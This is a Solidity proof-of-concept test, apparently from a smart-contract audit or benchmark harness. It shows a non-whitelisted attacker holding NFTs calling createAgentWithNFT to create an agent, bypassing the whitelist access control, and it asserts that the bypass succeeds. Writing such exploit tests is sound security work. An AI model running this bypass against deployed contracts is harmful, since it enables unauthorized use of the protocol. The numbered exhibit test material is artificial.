// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xB0B);
        MockERC721 nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 0);
        nft.mint(attacker, 1);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        _attacker(attacker);

        bytes32 projectId1 = projectId;
        bytes32 projectId2 = keccak256("project2");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId1,
            "base64Proposal",
            address(0),
            "serverURL",
            0
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // If _bypass reverted state or used another caller, perform the real call as attacker.
        if (blueprint.getLatestDeploymentRequestID(attacker) == bytes32(0)) {
            vm.prank(attacker);
            blueprint.createAgentWithNFT(
                projectId2,
                "base64Proposal2",
                address(0),
                "serverURL2",
                1
            );
        }

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "non-whitelisted attacker did not create an agent"
        );
        assertTrue(
            uint256(blueprint.nftTokenIdMap(0)) == 2 || uint256(blueprint.nftTokenIdMap(1)) == 2,
            "NFT token was not consumed by agent creation"
        );
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
    }
}
